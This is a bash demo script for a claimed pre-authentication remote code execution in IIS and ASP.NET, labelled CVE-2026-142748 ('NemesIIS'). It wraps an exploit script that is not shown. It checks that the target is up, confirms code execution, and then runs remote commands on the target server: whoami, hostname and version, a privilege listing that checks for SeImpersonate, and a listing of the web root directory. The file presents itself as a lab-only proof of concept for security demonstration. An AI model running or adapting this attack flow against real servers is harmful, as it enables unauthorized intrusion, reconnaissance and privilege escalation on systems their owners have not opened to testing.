#!/usr/bin/env bash
# NemesIIS / CVE-2026-142748 - guided PoC demo (check -> exec).
# Same look as nginx2root-lab (github.com/eduxcode/nginx2root-lab):
# gradient banner, [01] stages and a thin rule.
# Usage:
#   ./demo.sh http://192.168.56.20
#   WINSXS=amd64_netfx4-... ./demo.sh http://192.168.56.20   # stock variant
#
# By default the PoC uses the carrier C:\poc\carrier.aspx created by setup_windows.ps1.
# Use only on systems you own or have written authorization to test.

set -u

TARGET="${1:-}"
if [ -z "$TARGET" ]; then
    echo "usage: $0 http://WINDOWS-IP"
    echo "optional: WINSXS=amd64_netfx4-... $0 http://WINDOWS-IP"
    exit 1
fi

cd "$(dirname "$0")"
WINSXS="${WINSXS:-}"
ARGS=()
[ -n "$WINSXS" ] && ARGS+=(--winsxs "$WINSXS")

# ---------------------------------------------------------------------------
# Cores (mesma paleta do kit; desliga com NO_COLOR, forca com FORCE_COLOR)
# ---------------------------------------------------------------------------
if [ -n "${NO_COLOR:-}" ]; then
    COLOR=0
elif [ -n "${FORCE_COLOR:-}" ] || [ -t 1 ]; then
    COLOR=1
else
    COLOR=0
fi

c() {  # c <codigo-sgr> <texto>
    if [ "$COLOR" = 1 ]; then printf '\033[%sm%s\033[0m' "$1" "$2"; else printf '%s' "$2"; fi
}

STEP=0
rule() { c 38\;5\;245 "$(printf '%.0s─' $(seq 1 "${1:-60}"))"; }

step() {  # step <titulo> <detalhe>
    STEP=$((STEP + 1))
    printf '\n%s %s %s\n' \
        "$(c '1;38;5;213' "$(printf '[%02d]' "$STEP")")" \
        "$(c 1 "$(printf '%-12s' "$1")")" \
        "$(c 38\;5\;245 "${2:-}")"
    printf '     %s\n' "$(rule 48)"
}

banner() {
    local sub="CVE-2026-142748  ·  IIS + ASP.NET pre-auth RCE  ·  demo by eduxcode"
    local art=(
' _   _ _____ __  __ _____ ____ ___ ___ ____'
'| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|'
'|  \| |  _| | |\/| |  _| \___ \| | | |\___ \'
'| |\  | |___| |  | | |___ ___) | | | | ___) |'
'|_| \_|_____|_|  |_|_____|____/___|___|____/'
    )
    local grad=(196 202 214 220 226)   # vermelho -> ambar
    local width=${#sub}
    local line i pad
    for line in "${art[@]}"; do [ ${#line} -gt "$width" ] && width=${#line}; done

    printf '\n'
    i=0
    for line in "${art[@]}"; do
        pad=$(( (width - ${#line}) / 2 ))
        if [ "$COLOR" = 1 ]; then
            printf '\033[38;5;%sm%*s%s\033[0m\n' "${grad[$i]}" "$pad" "" "$line"
        else
            printf '%*s%s\n' "$pad" "" "$line"
        fi
        i=$((i + 1))
    done
    printf '%s\n' "$(rule "$width")"
    pad=$(( (width - ${#sub}) / 2 ))
    if [ "$COLOR" = 1 ]; then
        printf '\033[38;5;249m%*s%s\033[0m\n' "$pad" "" "$sub"
    else
        printf '%*s%s\n' "$pad" "" "$sub"
    fi
    printf '%s\n\n' "$(rule "$width")"
}

pause() {
    if [ -t 0 ]; then
        printf '\n'
        read -r -p "  $(c 38\;5\;75 '→') [Enter to continue]" _ || true
        printf '\n'
    fi
}

run() {
    printf '     %s %s\n' "$(c 38\;5\;75 '→')" "$(c 2 "$*")"
    "$@"
    local rc=$?
    if [ "$rc" = 0 ]; then
        printf '     %s %s\n' "$(c 38\;5\;114 '✓')" "exit=$rc"
    else
        printf '     %s %s\n' "$(c 38\;5\;221 '!')" "exit=$rc"
    fi
    return 0
}

clear
banner
printf '  %s %s\n' "$(c 38\;5\;75 '→')" "target  $(c 38\;5\;80 "$TARGET")"
printf '  %s %s\n' "$(c 38\;5\;75 '→')" "date    $(c 38\;5\;245 "$(date -u '+%Y-%m-%d %H:%M:%S UTC')")"
printf '  %s %s\n' "$(c 38\;5\;221 '!')" "$(c 2 'isolated lab - use only on authorized systems')"
pause

step "LIVE" "is the site up?"
run curl -sS -I --max-time 10 "$TARGET/"
pause

step "CHECK" "proof of execution (body + X-NemesIIS header)"
run python3 nemesiis.py --no-banner --target "$TARGET" --check "${ARGS[@]}"
pause

step "WHOAMI" "process identity (app pool)"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "whoami" "${ARGS[@]}"
pause

step "HOST" "hostname / OS version"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c hostname & ver" "${ARGS[@]}"
pause

step "PRIV" "app pool privileges (SeImpersonate)"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c whoami /priv" "${ARGS[@]}"
pause

step "FILES" "reading site files"
run python3 nemesiis.py --no-banner --target "$TARGET" --cmd "cmd /c dir C:\\inetpub\\wwwroot" "${ARGS[@]}"

printf '\n%s %s\n' "$(c 38\;5\;114 '✓')" "$(c 1 'demo done.')"
